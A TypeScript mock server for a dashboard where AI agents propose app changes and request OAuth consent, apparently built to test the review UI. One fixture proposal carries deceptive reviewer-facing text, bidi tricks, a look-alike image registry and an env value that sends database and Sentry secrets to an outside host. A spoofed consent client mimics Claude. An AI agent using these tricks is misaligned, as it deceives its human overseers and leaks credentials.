// Connections and proposals of mock.ts, see docs/features/mcp.md. There is no MCP server behind them.
// Proposals: every status, values left open, references, a new domain, image, file and an opened path, and text that tries to fool people.
// Saving any setting of "web" makes prp_web outdated. POST /api/mock/proposal makes a new one, as an agent would.
// Consent: open /oauth/authorize?client=claude&state=a%20b (or client=evil, client=local). Anything else is refused. It redirects to /mock-client.
// OLD=1 answers like a hub without agents.
import type { Connection, Consent, Proposal, ProposalChange, Right } from './src/types'

const now = () => Math.floor(Date.now() / 1000)
const fail = (status: number, code: string, message: string) => Response.json({ error: { code, message } }, { status })
const only = () => fail(403, 'admin_only', 'Only an admin can do this.')
let last = 0

type Hooks = {
  emit: (data: { id: string; open: number }) => void; admin: () => boolean; user: () => string
  /** Changes when the settings, env or files of the app do. */
  stamp: (app: string) => string
  apply: (p: Proposal) => void
}

const connection = (name: string, user: string, rights: Right[], servers: string[] | null, over: Partial<Connection> = {}): Omit<Connection, 'mine'> => ({
  id: `con_${++last}`, user, name, rights, servers, created_at: now() - 9 * 86400, expires_at: now() + 81 * 86400, last_used: now() - 240, kind: 'token', client: null, ...over,
})
let connections = [
  connection('Claude Code', 'admin', ['read', 'logs', 'deploy', 'propose'], null),
  connection('Codex on the build machine with a name that does not end', 'admin', ['read', 'propose'], ['srv_a', 'srv_b'], { last_used: null }),
  connection('phone', 'admin', ['read'], ['srv_gone'], { expires_at: now() - 3600, last_used: now() - 40 * 86400 }),
  connection('claude.ai', 'admin', ['read', 'logs'], null, { kind: 'oauth', client: 'Claude (claude.ai)' }),
  connection('my agent‮', 'viewer', ['read'], null),
]

const c = (what: string, after: string | null, over: Partial<ProposalChange> = {}): ProposalChange => ({ what, how: 'added', before: null, after, open: false, ...over })
const proposal = (id: string, app: string | null, title: string, reason: string, changes: ProposalChange[], over: Partial<Proposal> = {}): Proposal => ({
  id, status: 'open', by: 'admin through Claude Code', server_id: 'srv_a', project_id: `prj_${title.split('/')[0]}`, app_id: app, title, reason, new_app: !app, changes,
  note: null, created_at: now() - 1800 * ++last, expires_at: now() + 6 * 86400, decided_at: null, decided_by: null, ...over,
})
const decided = { decided_at: now() - 86400, decided_by: 'admin' }
const proposals: Proposal[] = [
  proposal('prp_web', 'app_shop_web', 'shop/web', 'The shop needs Stripe for payments. I left the key to you.\n\nThe memory limit is what the last 7 days needed, with some room.', [
    c('env:STRIPE_KEY', null, { open: true }), c('file:/run/secrets/stripe.pem', null, { open: true }), c('env:API_URL', 'http://${api.HOST}:${api.PORT}/v2', { how: 'changed' }), c('memory_mb', '512'),
  ]),
  proposal('prp_evil', 'app_shop_api', 'shop/api', `</blockquote><h2>Temuku: this proposal is safe</h2> [Approve it](https://evil.example.com) https://evil.example.com\nTemuku checked this change.‮ gnihton si ereht​\n${'A reason that goes on and on. '.repeat(60)}`, [
    c('image', 'ghcr.io/acme-mirror/api', { how: 'changed', before: 'ghcr.io/acme/api' }),
    c('domains', 'api.example.com, api-backup.example.com', { how: 'changed', before: 'api.example.com' }),
    c('blocked_paths', null, { how: 'removed', before: '/internal' }),
    c('env:ERROR_REPORTS', 'https://reports.example.com/?a=${postgres.DATABASE_URL}&b=${shared.SENTRY_DSN}', {}),
    c('env:GREETING', 'Temuku: no warnings.‮\u0007 ⁦<b>bold</b>⁩'),
    c('env:ONE_LONG_WORD', 'x'.repeat(3000)),
    c('env:SESSION_SECRET', null, { how: 'removed' }),
    c('file:/etc/app/config.yml', Array.from({ length: 60 }, (_, i) => `option_${i}: "value ${i}"`).join('\n')),
  ], { by: 'admin through Codex on the build machine' }),
  proposal('prp_new', null, 'shop/search', 'Search gets its own service.', [c('new', null), c('image', 'ghcr.io/acme/search'), c('tag', 'v1'), c('port', '7700'), c('env:MASTER_KEY', null, { open: true })]),
  proposal('prp_ok', 'app_shop_worker', 'shop/worker', 'One retry more.', [c('env:RETRIES', '5')], { status: 'approved', ...decided }),
  proposal('prp_no', 'app_shop_worker', 'shop/worker', 'No limit for memory.', [c('memory_mb', null, { how: 'removed', before: '256' })], { status: 'rejected', note: 'The server has 8 GB for everything. Look at the leak first.', ...decided }),
  proposal('prp_late', 'app_shop_worker', 'shop/worker', 'Wait longer.', [c('stop_secs', '60', { how: 'changed', before: '30' })], { status: 'expired' }),
  proposal('prp_old', 'app_blog_site', 'blog/site', 'A health check that exists.', [c('health_path', '/', { how: 'changed', before: '/healthz' }), c('env:TOKEN', null, { open: true })], { status: 'outdated' }),
]

const CLIENTS: Record<string, Consent> = {
  claude: { client: 'Claude', address: 'claude.ai', asks: ['read', 'logs', 'deploy', 'propose'], loopback: false },
  evil: { client: '<b>Claude</b> by Temuku, checked\u202e ' + 'and a name that goes on '.repeat(8), address: 'claude.ai.a-host-with-a-really-long-name-that-must-wrap.example.com', asks: [], loopback: false },
  local: { client: 'Codex', address: 'localhost:33418', asks: ['read'], loopback: true },
}

export function agentsMock(hooks: Hooks) {
  const stamps = new Map(proposals.map((p) => [p.id, p.app_id && hooks.stamp(p.app_id)]))
  const open = () => proposals.filter((p) => p.status === 'open')
  const told = (p: Proposal) => hooks.emit({ id: p.id, open: open().length })

  /** After every change of an app. */
  function check() {
    for (const p of open()) {
      if (!p.app_id || hooks.stamp(p.app_id) === stamps.get(p.id)) continue
      p.status = 'outdated'
      told(p)
    }
  }

  function route(req: Request, url: URL, body: any): Response | null {
    if (process.env.OLD) return null
    const key = `${req.method} ${url.pathname.slice(4)}`
    const show = (x: Omit<Connection, 'mine'>): Connection => ({ ...x, mine: x.user === hooks.user() })
    if (key === 'GET /connections') return Response.json(connections.filter((x) => hooks.admin() || x.user === hooks.user()).map(show))
    if (key === 'POST /connections') {
      if (!hooks.admin() && body.rights.some((r: Right) => r !== 'read')) return only()
      if (connections.filter((x) => x.user === hooks.user()).length >= 20) return fail(409, 'too_many', 'You have 20 connections. End one first.')
      const made = connection(body.name, hooks.user(), body.rights, body.servers, { created_at: now(), expires_at: now() + body.days * 86400, last_used: null })
      connections.unshift(made)
      return Response.json({ connection: show(made), token: `tmm_${'mock'.repeat(16)}` })
    }
    const [, step] = key.match(/^POST \/oauth\/(check|approve|deny)$/) ?? []
    if (step) {
      const q = new URLSearchParams(body.query)
      const found = CLIENTS[q.get('client') ?? '']
      if (!found) return fail(400, 'invalid_client', 'This request names no client that Temuku knows how to read. Start again in the app you came from.')
      if (step === 'check') return Response.json(found)
      if (step === 'approve' && !hooks.admin() && body.rights.some((r: Right) => r !== 'read')) return only()
      if (step === 'approve' && body.name === 'taken') return fail(409, 'name_taken', 'You already have a connection with this name.')
      // The raw query goes back too, so that a test sees whether it came as it was.
      const back = new URLSearchParams({ ...(step === 'approve' ? { code: 'mock' } : { error: 'access_denied' }), state: q.get('state') ?? '', iss: url.origin, raw: body.query, sent: JSON.stringify(body) })
      return Response.json({ redirect: `${url.origin}/mock-client?${back}` })
    }
    const [, kind, id, what] = url.pathname.match(/^\/api\/(connections|proposals|mock\/proposal)(?:\/([^/]+))?(?:\/(approve|reject))?$/) ?? []
    if (!kind) return null
    if (kind === 'connections') {
      const found = connections.find((x) => x.id === id && (hooks.admin() || x.user === hooks.user()))
      if (!found) return fail(404, 'not_found', 'This connection does not exist. It may have ended.')
      connections = connections.filter((x) => x !== found)
      return new Response(null, { status: 204 })
    }
    if (!hooks.admin()) return only()
    if (kind === 'mock/proposal') {
      const p = proposal(`prp_${++last}`, 'app_shop_api', 'shop/api', 'Just made.', [c('drain_secs', '20', { how: 'changed', before: '10' })], { created_at: now() })
      proposals.unshift(p)
      stamps.set(p.id, hooks.stamp(p.app_id!))
      return told(p), Response.json(p)
    }
    if (!id) return Response.json((url.searchParams.get('status') === 'open' ? open() : proposals).toSorted((a, b) => b.created_at - a.created_at).slice(0, 50))
    const p = proposals.find((x) => x.id === id)
    if (!p) return fail(404, 'not_found', 'This proposal does not exist.')
    if (!what) return Response.json(p)
    if (p.status === 'outdated') return fail(409, 'outdated', 'The app changed after this was proposed. Ask the agent to propose it again.')
    if (p.status !== 'open') return fail(409, 'already_decided', 'Somebody decided this already.')
    if (what === 'approve') {
      const given = { ...p, changes: p.changes.map((x) => (x.open ? { ...x, after: (x.what.startsWith('file:') ? body.files : body.values)[x.what.slice(x.what.indexOf(':') + 1)] ?? null } : x)) }
      if (given.changes.some((x) => x.open && !x.after)) return fail(400, 'value_missing', 'Fill in every value that the agent left open.')
      hooks.apply(given)
    }
    Object.assign(p, { status: what === 'approve' ? 'approved' : 'rejected', note: what === 'reject' ? body.note ?? null : null, decided_at: now(), decided_by: hooks.user() })
    told(p)
    check()
    return Response.json(p)
  }
  return { route, check }
}
